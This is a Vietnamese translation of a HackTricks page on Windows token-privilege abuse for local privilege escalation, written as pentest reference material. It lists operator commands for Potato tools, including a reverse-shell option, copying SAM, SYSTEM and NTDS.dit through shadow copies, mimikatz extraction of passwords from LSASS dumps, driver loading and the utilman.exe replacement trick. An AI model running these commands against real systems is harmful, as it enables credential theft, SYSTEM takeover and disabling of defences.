# <span class="translation-source-anchor" id="abusing-tokens"></span>Lạm dụng Token

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tokens"></span>Token

Nếu bạn **chưa biết Windows Access Token là gì** , hãy đọc trang này trước khi tiếp tục:


{{#ref}}
access-tokens.md
{{#endref}}

**Bạn có thể nâng cấp đặc quyền bằng cách lạm dụng các token mình đang có.**

### SeImpersonatePrivilege

Đặc quyền này cho phép một tiến trình mạo danh (nhưng không tạo) một token khi nó có thể lấy được handle tới token đó. Có thể lấy được token có đặc quyền từ một dịch vụ Windows (DCOM) bằng cách khiến dịch vụ đó xác thực NTLM tới một khai thác, sau đó cho phép thực thi một tiến trình với đặc quyền SYSTEM.<sup>[[2]](#references)</sup> Có thể khai thác kỹ thuật nền tảng này bằng các công cụ như [JuicyPotato](https://github.com/ohpe/juicy-potato), [RogueWinRM](https://github.com/antonioCoco/RogueWinRM) (yêu cầu tắt WinRM), [SweetPotato](https://github.com/CCob/SweetPotato) và [PrintSpoofer](https://github.com/itm4n/PrintSpoofer).

Một ứng dụng web chỉ lắng nghe trên loopback có thể là một hướng điều tra ép buộc riêng nếu người dùng cục bộ có thể truy cập một endpoint đã xác thực, endpoint này gửi yêu cầu đến URL do bên gọi chọn dưới danh tính có đặc quyền cao hơn. Kiểm tra quyền truy cập và các giới hạn URL của endpoint, danh tính thực tế của client gửi yêu cầu đi và cách thức xác thực, cũng như việc client đó có thể truy cập listener do người dùng có đặc quyền thấp hơn kiểm soát hay không. Chỉ riêng `SeImpersonatePrivilege` được bật, một listener IIS hoặc tham số tìm nạp URL không chứng minh được rằng có token đặc quyền hay đường dẫn nâng cấp đặc quyền. Chỉ thực hiện rà soát thụ động; không gửi yêu cầu ép buộc trong quá trình liệt kê. Xem tài liệu của Microsoft về [mạo danh client](https://learn.microsoft.com/en-us/windows/win32/secauthz/client-impersonation) và [danh tính nhóm ứng dụng IIS](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities).

Ghi chú hiện đại dành cho người vận hành:

- **JuicyPotato đã lỗi thời**: trên Windows 10 1809+/Server 2019+, hãy ưu tiên **GodPotato**, **SigmaPotato**, **PrintNotifyPotato**, **RoguePotato**, **SharpEfsPotato/EfsPotato**, hoặc **PrintSpoofer** , tùy thuộc vào bề mặt RPC/COM nào vẫn có thể truy cập.
- Nếu bạn xâm nhập được một dịch vụ chạy dưới tài khoản **`LOCAL SERVICE`** hoặc **`NETWORK SERVICE`** và `whoami /priv` hiển thị **token bị lọc** không có `SeImpersonatePrivilege`/`SeAssignPrimaryTokenPrivilege`, trước tiên hãy khôi phục **bộ đặc quyền mặc định** của tài khoản (ví dụ bằng **FullPowers**), sau đó thử lại nhóm công cụ potato.<sup>[[3]](#references)</sup>
- Một số nhánh mới hơn dễ sử dụng hơn đối với người vận hành so với các công cụ ban đầu. Ví dụ, **SigmaPotato** bổ sung khả năng thực thi bằng reflection/trong bộ nhớ và tương thích với Windows hiện đại, còn **PrintNotifyPotato** lạm dụng dịch vụ COM PrintNotify và thường hữu ích khi đường đi Spooler cổ điển bị tắt.

```cmd
FullPowers.exe -c "cmd /c whoami /priv" -z
GodPotato.exe -cmd "cmd /c whoami"
SigmaPotato.exe --revshell <ip> <port>
PrintNotifyPotato.exe whoami
```


{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}


{{#ref}}
juicypotato.md
{{#endref}}

### SeAssignPrimaryPrivilege

Đặc quyền này rất giống với **SeImpersonatePrivilege**; nó sử dụng **cùng phương pháp** để lấy token có đặc quyền.\
Sau đó, đặc quyền này cho phép **gán token chính** cho một tiến trình mới/đang tạm dừng. Với token mạo danh có đặc quyền, bạn có thể tạo ra một token chính (DuplicateTokenEx).\
Với token này, bạn có thể tạo một **tiến trình mới** bằng 'CreateProcessAsUser' hoặc tạo một tiến trình ở trạng thái tạm dừng rồi **đặt token** (nói chung, bạn không thể sửa đổi token chính của một tiến trình đang chạy).<sup>[[2]](#references)</sup>

### SeTcbPrivilege

Nếu đã bật đặc quyền này cho token, bạn có thể dùng **KERB_S4U_LOGON** để lấy **token mạo danh** cho bất kỳ người dùng nào khác mà không cần biết thông tin xác thực, **thêm một nhóm tùy ý** (quản trị viên) vào token, đặt **mức toàn vẹn** của token thành "**trung bình**", rồi gán token này cho **luồng hiện tại** (SetThreadToken).<sup>[[2]](#references)</sup>

### SeBackupPrivilege

Đặc quyền này khiến hệ thống **cấp quyền đọc toàn bộ** đối với mọi tệp (chỉ áp dụng cho thao tác đọc). Đặc quyền này được dùng để **đọc hàm băm mật khẩu của các tài khoản Quản trị viên cục bộ** từ sổ đăng ký. Sau đó, có thể dùng các công cụ như "**psexec**" hoặc "**wmiexec**" cùng với hàm băm (kỹ thuật Pass-the-Hash). Tuy nhiên, kỹ thuật này không hoạt động trong hai trường hợp: khi tài khoản Quản trị viên cục bộ bị vô hiệu hóa, hoặc khi có chính sách loại bỏ quyền quản trị của các Quản trị viên cục bộ kết nối từ xa.<sup>[[2]](#references)</sup>\
Trên thực tế, quy trình tích hợp đáng tin cậy nhất thường là **VSS + `robocopy /b`**: tạo/hiển thị bản sao shadow, sau đó sao chép `SAM`/`SYSTEM` hoặc `NTDS.dit` ở **chế độ sao lưu**, qua đó bỏ qua các ACL của tệp.<sup>[[4]](#references)</sup>

```cmd
:: shadow.txt
set context persistent nowriters
add volume c: alias tk
create
expose %tk% z:

:: then copy sensitive files from the snapshot
diskshadow /s shadow.txt
robocopy /b z:\Windows\System32\Config C:\temp SAM SYSTEM SECURITY
robocopy /b z:\Windows\NTDS C:\temp ntds.dit
```

Bạn có thể **lạm dụng đặc quyền này** bằng cách:

- [https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1](https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1)
- [https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug](https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug)
- theo dõi **IppSec** trong [https://www.youtube.com/watch?v=IfCysW0Od8w\&t=2610\&ab_channel=IppSec](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610&ab_channel=IppSec)
- Hoặc như được giải thích trong phần **nâng cao đặc quyền với Backup Operators** của:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### SeRestorePrivilege

Đặc quyền này cấp **quyền ghi** vào mọi tệp hệ thống, bất kể Danh sách Kiểm soát Truy cập (ACL) của tệp. Đặc quyền này mở ra nhiều khả năng leo thang đặc quyền, bao gồm khả năng **sửa đổi dịch vụ**, chiếm quyền điều khiển DLL và thiết lập **trình gỡ lỗi** thông qua Image File Execution Options, cùng nhiều kỹ thuật khác.<sup>[[2]](#references)</sup>

### SeCreateTokenPrivilege

SeCreateTokenPrivilege là một đặc quyền mạnh, đặc biệt hữu ích khi người dùng có khả năng mạo danh token, nhưng cũng hữu ích khi không có SeImpersonatePrivilege. Khả năng này phụ thuộc vào việc mạo danh một token đại diện cho cùng người dùng và có mức toàn vẹn không vượt quá mức của tiến trình hiện tại.<sup>[[2]](#references)</sup>

**Các điểm chính:**

- **Mạo danh mà không cần SeImpersonatePrivilege:** Có thể tận dụng SeCreateTokenPrivilege để leo thang đặc quyền (EoP) bằng cách mạo danh token trong những điều kiện cụ thể.
- **Điều kiện để mạo danh token:** Để mạo danh thành công, token mục tiêu phải thuộc về cùng người dùng và có mức toàn vẹn thấp hơn hoặc bằng mức toàn vẹn của tiến trình thực hiện việc mạo danh.
- **Tạo và sửa đổi token mạo danh:** Người dùng có thể tạo token mạo danh rồi nâng cao token này bằng cách thêm SID (Mã định danh bảo mật) của một nhóm có đặc quyền.

### SeLoadDriverPrivilege

Đặc quyền này cho phép một tiến trình **nạp và gỡ nạp trình điều khiển thiết bị** bằng cách tạo một mục trong sổ đăng ký với các giá trị `ImagePath` và `Type` cụ thể. Vì quyền ghi trực tiếp vào `HKLM` (HKEY_LOCAL_MACHINE) bị hạn chế, thay vào đó có thể dùng `HKCU` (HKEY_CURRENT_USER). Tuy nhiên, cần có một đường dẫn cụ thể để kernel nhận diện mục nhập `HKCU` là cấu hình trình điều khiển.<sup>[[2]](#references)</sup>

Ngày nay, cách khai thác thường dùng là **BYOVD** (tự mang theo trình điều khiển có lỗ hổng): tải một trình điều khiển kernel **đã ký nhưng có lỗ hổng** , sau đó dùng các IOCTL của nó để vô hiệu hóa biện pháp bảo vệ hoặc chuyển sang thực thi mã trong kernel. Lưu ý rằng trên các bản dựng Windows 11/Server mới đây, **danh sách chặn trình điều khiển có lỗ hổng của Microsoft** và/hoặc **HVCI/Memory Integrity** thường khiến các chuỗi khai thác công khai cũ không còn hoạt động; vì vậy, các ví dụ kiểu `szkg64.sys` kinh điển không còn đáng tin cậy trong mọi trường hợp.

Đường dẫn này là `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName`, trong đó `<RID>` là Relative Identifier của người dùng hiện tại. Trong `HKCU`, phải tạo toàn bộ đường dẫn này và đặt hai giá trị:<sup>[[2]](#references)</sup>

- `ImagePath`, là đường dẫn đến tệp nhị phân sẽ được thực thi
- `Type`, với giá trị `SERVICE_KERNEL_DRIVER` (`0x00000001`).

**Các bước thực hiện:**

1. Do quyền ghi bị hạn chế, hãy truy cập `HKCU` thay vì `HKLM`.
2. Tạo đường dẫn `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName` trong `HKCU`, trong đó `<RID>` đại diện cho Relative Identifier của người dùng hiện tại.
3. Đặt `ImagePath` thành đường dẫn thực thi của tệp nhị phân.
4. Đặt `Type` thành `SERVICE_KERNEL_DRIVER` (`0x00000001`).

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

Các cách khác để lạm dụng đặc quyền này trong [https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege)

### SeTakeOwnershipPrivilege

Đặc quyền này tương tự **SeRestorePrivilege**. Chức năng chính của nó cho phép một tiến trình **nhận quyền sở hữu một đối tượng**, qua đó bỏ qua yêu cầu phải có quyền truy cập tùy ý rõ ràng bằng cách cấp quyền WRITE_OWNER. Quy trình này trước tiên giành quyền sở hữu khóa registry cần thao tác để có thể ghi, sau đó thay đổi DACL nhằm cho phép các thao tác ghi.<sup>[[2]](#references)</sup>

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant <your_username>:F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

### SeDebugPrivilege

Đặc quyền này cho phép **gỡ lỗi các tiến trình khác**, bao gồm cả việc đọc và ghi bộ nhớ của chúng. Có thể tận dụng đặc quyền này với nhiều chiến lược chèn mã vào bộ nhớ, có khả năng né tránh hầu hết các giải pháp diệt virus và ngăn chặn xâm nhập trên máy chủ.<sup>[[2]](#references)</sup>

Trên Windows hiện đại, hãy nhớ rằng `SeDebugPrivilege` thường đủ để mở **các tiến trình SYSTEM không được bảo vệ** và sao chép token của chúng, nhưng **không** đảm bảo bạn có thể truy cập **LSASS**. Nếu bật **RunAsPPL / LSA Protection** , các tiến trình không được bảo vệ không thể đọc hoặc chèn mã vào LSASS, ngay cả khi có `SeDebugPrivilege`. Trong trường hợp đó, hãy đánh cắp token từ một tiến trình SYSTEM khác không chạy PPL, hoặc kết hợp với cách vượt qua PPL/BYOVD thay vì cho rằng `procdump` sẽ hoạt động. Để xem ví dụ đầy đủ về sao chép token bằng `SeDebugPrivilege` + `SeImpersonatePrivilege`, hãy xem [trang này](sedebug-+-seimpersonate-copy-token.md).

#### <span class="translation-source-anchor" id="dump-memory"></span>Kết xuất bộ nhớ

Bạn có thể dùng [ProcDump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) trong [bộ SysInternals Suite](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite) để **chụp bộ nhớ của một tiến trình**. Cụ thể, điều này có thể áp dụng cho tiến trình **Dịch vụ Hệ thống con Cơ quan Bảo mật Cục bộ (**[**LSASS**](https://en.wikipedia.org/wiki/Local_Security_Authority_Subsystem_Service)**)** , chịu trách nhiệm lưu trữ thông tin xác thực của người dùng sau khi người dùng đăng nhập thành công vào hệ thống.

Sau đó, bạn có thể tải bản kết xuất này vào mimikatz để lấy mật khẩu:

```
mimikatz.exe
mimikatz # log
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

Có thể có sẵn bản kết xuất LSASS đã lưu trước đó ở dạng có thể đọc được, ngay cả khi tài khoản hiện tại không có quyền thu thập dữ liệu từ tiến trình đang chạy được bảo vệ. Chỉ xem tệp kết xuất hoặc tệp lưu trữ có tên tương tự là manh mối: hãy xác minh quyền truy cập và nội dung, sau đó đánh giá xem thông tin xác thực khôi phục được còn hợp lệ và có cấp quyền truy cập ở mức đặc quyền cao hơn hay không. Chỉ riêng tên tệp không chứng minh được rằng tệp lưu trữ có chứa bản kết xuất hoặc thông tin xác thực có thể sử dụng lại.

#### <span class="translation-source-anchor" id="rce"></span>Thực thi mã từ xa (RCE)

Nếu muốn có shell `NT SYSTEM`, bạn có thể dùng:

- [**Khai thác SeDebugPrivilege (C++)**](https://github.com/bruno-1337/SeDebugPrivilege-Exploit)
- [**PoC SeDebugPrivilege (C#)**](https://github.com/daem0nc0re/PrivFu/tree/main/PrivilegedOperations/SeDebugPrivilegePoC)
- [**psgetsys.ps1 (Tập lệnh Powershell)**](https://raw.githubusercontent.com/decoder-it/psgetsystem/master/psgetsys.ps1)

```bash
# Get the PID of a process running as NT SYSTEM
import-module psgetsys.ps1; [MyProcess]::CreateProcessFromParent(<system_pid>,<command_to_execute>)
```

### SeManageVolumePrivilege

Quyền này (Thực hiện các tác vụ bảo trì ổ đĩa) có thể hỗ trợ các thao tác đặc quyền trên ổ đĩa, nhưng bản thân nó không đảm bảo có được tay nắm ổ đĩa thô có thể đọc hoặc quyền truy cập tùy ý vào tệp. ACL của thiết bị, trạng thái mã thông báo, phiên bản Windows và thao tác được yêu cầu đều có ảnh hưởng. Thay vào đó, thao tác điều khiển ổ đĩa được cho phép có thể thay đổi ACL của hệ thống tệp; đây là hành động làm thay đổi dữ liệu và có khả năng ảnh hưởng đến toàn bộ ổ đĩa. Trên máy chủ CA, việc lạm dụng chứng chỉ cũng đòi hỏi quyền truy cập vào vật liệu khóa riêng có thể sử dụng; các tệp được EFS bảo vệ vẫn cần khóa giải mã hoặc khôi phục được cấp quyền. Xem các điều kiện tiên quyết chi tiết bên dưới.<sup>[[5]](#references)</sup>

Xem các kỹ thuật chi tiết và biện pháp giảm thiểu:

{{#ref}}
semanagevolume-perform-volume-maintenance-tasks.md
{{#endref}}

## <span class="translation-source-anchor" id="check-privileges"></span>Kiểm tra đặc quyền

```
whoami /priv
```

Các **mã thông báo xuất hiện ở trạng thái Đã tắt** thường có thể được bật, vì vậy bạn thường có thể lạm dụng cả đặc quyền _Đã bật_ và _Đã tắt_ .

### <span class="translation-source-anchor" id="enable-all-the-tokens"></span>Bật tất cả mã thông báo

Nếu bạn có các đặc quyền bị tắt, bạn có thể dùng tập lệnh [**EnableAllTokenPrivs.ps1**](https://raw.githubusercontent.com/fashionproof/EnableAllTokenPrivs/master/EnableAllTokenPrivs.ps1) để bật tất cả mã thông báo:

```bash
.\EnableAllTokenPrivs.ps1
whoami /priv
```

Hoặc dùng **tập lệnh** được nhúng trong [**bài đăng**](https://www.leeholmes.com/adjusting-token-privileges-in-powershell/) này.

## <span class="translation-source-anchor" id="table"></span>Bảng

Bảng tổng hợp đầy đủ về quyền token tại [https://github.com/gtworek/Priv2Admin](https://github.com/gtworek/Priv2Admin); phần tóm tắt dưới đây chỉ liệt kê các cách trực tiếp khai thác quyền để có được phiên quản trị viên hoặc đọc các tệp nhạy cảm.<sup>[[1]](#references)</sup>

| Quyền                  | Tác động      | Công cụ                    | Cách thực thi                                                                                                                                                                                                                                                                                                                                     | Ghi chú                                                                                                                                                                                                                                                                                                                        |
| -------------------------- | ----------- | ----------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **`SeAssignPrimaryToken`** | _**Quản trị viên**_ | Công cụ bên thứ ba          | _"Điều này cho phép người dùng mạo danh token và leo thang đặc quyền lên NT SYSTEM bằng các công cụ như potato.exe, rottenpotato.exe và juicypotato.exe"_                                                                                                                                                                                                      | Cảm ơn [Aurélien Chalot](https://twitter.com/Defte_) đã cập nhật. Tôi sẽ sớm thử diễn đạt lại nội dung này theo dạng hướng dẫn từng bước dễ làm theo hơn.                                                                                                                                                                                         |
| **`SeBackup`**             | **Mối đe dọa**  | _**Lệnh tích hợp sẵn**_ | Đọc các tệp nhạy cảm bằng `robocopy /b` hoặc các tiện ích sao chép chuyên dụng hỗ trợ SeBackup.                                                                                                                                                                                                                                                                 | <p>- Rất hữu ích với `SAM`/`SYSTEM`, `SECURITY`, `NTDS.dit`, và đôi khi là `%WINDIR%\MEMORY.DMP`.<br><br>- `robocopy` tiện dụng, nhưng các cmdlet/API SeBackup chuyên dụng thường linh hoạt hơn khi xử lý các tệp đang bị khóa hoặc mở.</p>                                                                                                   |
| **`SeCreateToken`**        | _**Quản trị viên**_ | Công cụ bên thứ ba          | Tạo token tùy ý, bao gồm cả quyền quản trị viên cục bộ, bằng `NtCreateToken`.                                                                                                                                                                                                                                                                          |                                                                                                                                                                                                                                                                                                                                |
| **`SeDebug`**              | _**Quản trị viên**_ | **PowerShell**          | Nhân bản token SYSTEM **không thuộc PPL** hoặc trích xuất bộ nhớ từ một tiến trình không được bảo vệ.                                                                                                                                                                                                                                                                 | <p>Việc trích xuất LSASS thường bị chặn nếu bật RunAsPPL/LSA Protection.</p><p>Có thể tìm thấy tập lệnh tại [FuzzySecurity](https://github.com/FuzzySecurity/PowerShell-Suite/blob/master/Conjure-LSASS.ps1)</p>                                                                                                               |
| **`SeImpersonate`**        | _**Quản trị viên**_ | Công cụ bên thứ ba          | Dùng **họ công cụ Potato** / kỹ thuật mạo danh qua named pipe để tạo tiến trình với quyền SYSTEM (`PrintSpoofer`, `RoguePotato`, `GodPotato`, `SigmaPotato`, `PrintNotifyPotato`, v.v.).                                                                                                                                                                                    | <p>Thiết thực nhất khi dùng từ các tài khoản dịch vụ như IIS APPPOOL, MSSQL, tác vụ đã lên lịch hoặc bất kỳ ngữ cảnh nào đã có `SeImpersonatePrivilege`.</p>                                                                                                                                                                            |
| **`SeLoadDriver`**         | _**Quản trị viên**_ | Công cụ của bên thứ ba          | <p>1. Tải một trình điều khiển nhân đã ký nhưng có lỗ hổng (BYOVD)<br>2. Dùng các IOCTL của trình điều khiển để có quyền đọc/ghi nhân, vô hiệu hóa công cụ bảo mật hoặc nâng quyền lên SYSTEM<br><br>Ngoài ra, có thể dùng đặc quyền này để gỡ tải các trình điều khiển liên quan đến bảo mật bằng lệnh tích hợp `fltMC`, chẳng hạn như `fltMC sysmondrv`</p>                     | <p>Các trình điều khiển công khai cũ như `szkg64.sys` ngày càng bị chặn trên các phiên bản Windows hiện đại bởi danh sách chặn trình điều khiển có lỗ hổng / HVCI.</p>                                                                                                                                                                               |
| **`SeRestore`**            | _**Quản trị viên**_ | **PowerShell**          | <p>1. Khởi chạy PowerShell/ISE khi có đặc quyền SeRestore.<br>2. Bật đặc quyền bằng <a href="https://github.com/gtworek/PSBits/blob/master/Misc/EnableSeRestorePrivilege.ps1">Enable-SeRestorePrivilege</a>).<br>3. Đổi tên utilman.exe thành utilman.old<br>4. Đổi tên cmd.exe thành utilman.exe<br>5. Khóa bảng điều khiển rồi nhấn Win+U</p> | <p>Một số phần mềm diệt vi-rút có thể phát hiện cuộc tấn công này.</p><p>Phương pháp thay thế dựa trên việc thay thế các tệp nhị phân dịch vụ được lưu trong "Program Files" bằng chính đặc quyền đó</p>                                                                                                                                                            |
| **`SeTakeOwnership`**      | _**Quản trị viên**_ | _**Lệnh tích hợp**_ | <p>1. `takeown.exe /f "%windir%\system32"`<br>2. `icacls.exe "%windir%\system32" /grant "%username%":F`<br>3. Đổi tên cmd.exe thành utilman.exe<br>4. Khóa bảng điều khiển rồi nhấn Win+U</p>                                                                                                                                       | <p>Một số phần mềm diệt vi-rút có thể phát hiện cuộc tấn công này.</p><p>Phương pháp thay thế dựa trên việc thay thế các tệp nhị phân dịch vụ được lưu trong "Program Files" bằng chính đặc quyền đó.</p>                                                                                                                                                           |
| **`SeTcb`**                | _**Quản trị viên**_ | Công cụ của bên thứ ba          | <p>Thao túng token để bao gồm quyền quản trị viên cục bộ. Có thể cần SeImpersonate.</p><p>Cần xác minh.</p>                                                                                                                                                                                                                                     |                                                                                                                                                                                                                                                                                                                                |

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [gtworek/Priv2Admin - các phương thức khai thác từ đặc quyền Windows lên quyền quản trị](https://github.com/gtworek/Priv2Admin)
- [2] [Lạm dụng đặc quyền token để nâng quyền cục bộ (LPE)](https://github.com/hatRiot/token-priv/blob/master/abusing_token_eop_1.0.txt)
- [3] [itm4n – Trả lại đặc quyền cho tôi! được không?](https://itm4n.github.io/localservice-privileges/)
- [4] [Microsoft – Robocopy (chế độ sao lưu `/b` bỏ qua kiểm tra ACL của tệp/thư mục)](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [5] [Microsoft – Thực hiện các tác vụ bảo trì ổ đĩa (SeManageVolumePrivilege)](https://learn.microsoft.com/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/perform-volume-maintenance-tasks)
- [6] [0xdf – HTB: Certificate (SeManageVolumePrivilege → trích xuất khóa CA → chứng chỉ vàng)](https://0xdf.gitlab.io/2025/10/04/htb-certificate.html)

{{#include ../../banners/hacktricks-training.md}}
